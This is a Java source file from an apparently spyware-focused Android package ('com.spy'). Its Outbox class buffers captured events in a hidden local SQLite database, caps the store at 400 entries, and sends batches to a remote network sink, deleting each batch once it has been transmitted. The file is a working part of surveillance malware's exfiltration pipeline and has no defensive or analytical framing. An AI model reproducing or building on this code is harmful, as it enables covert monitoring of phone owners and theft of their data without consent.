package com.spy;

import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.database.sqlite.SQLiteOpenHelper;

public final class Outbox extends SQLiteOpenHelper {

    private static final int CAP = 400;
    private static Outbox box;

    public Outbox(Context c) {
        super(c, "spy.db", null, 1);
    }

    private static Outbox get(Context c) {
        if (box == null) box = new Outbox(c.getApplicationContext());
        return box;
    }

    @Override public void onCreate(SQLiteDatabase sq) {
        sq.execSQL("CREATE TABLE ev (id INTEGER PRIMARY KEY AUTOINCREMENT, kind TEXT, body TEXT, ts INTEGER)");
    }

    @Override public void onUpgrade(SQLiteDatabase sq, int a, int b) {}

    public static void add(Context c, String kind, String body) {
        if (body == null || body.isEmpty()) return;
        ContentValues v = new ContentValues();
        v.put("kind", kind);
        v.put("body", body);
        v.put("ts", System.currentTimeMillis());
        try {
            SQLiteDatabase sq = get(c).getWritableDatabase();
            sq.insert("ev", null, v);
            sq.execSQL("DELETE FROM ev WHERE id NOT IN "
                    + "(SELECT id FROM ev ORDER BY id DESC LIMIT " + CAP + ")");
        } catch (Exception ignored) {}
    }

    public static void flush(Ops.Sink sink) {
        Context c = SpyInit.ctx();
        if (c == null) return;
        try {
            SQLiteDatabase sq = get(c).getWritableDatabase();
            Cursor cur = sq.rawQuery("SELECT id, kind, body, ts FROM ev ORDER BY id LIMIT 40", null);
            StringBuilder ids = new StringBuilder();
            while (cur.moveToNext()) {
                String line = "event " + cur.getString(1) + " " + cur.getLong(3) + " " + cur.getString(2);
                sink.send(Net.RESP, 0, line.getBytes());
                ids.append(cur.getLong(0)).append(",");
            }
            cur.close();
            if (ids.length() > 0) {
                sq.execSQL("DELETE FROM ev WHERE id IN (" + ids.substring(0, ids.length() - 1) + ")");
            }
        } catch (Exception ignored) {}
    }

    public static String dump() {
        Context c = SpyInit.ctx();
        StringBuilder sb = new StringBuilder();
        try {
            Cursor cur = get(c).getReadableDatabase()
                    .rawQuery("SELECT kind, body, ts FROM ev ORDER BY id DESC LIMIT 60", null);
            while (cur.moveToNext()) {
                sb.append(cur.getString(2)).append(" ").append(cur.getString(0))
                  .append(" ").append(cur.getString(1)).append("\n");
            }
            cur.close();
        } catch (Exception ignored) {}
        return sb.toString();
    }
}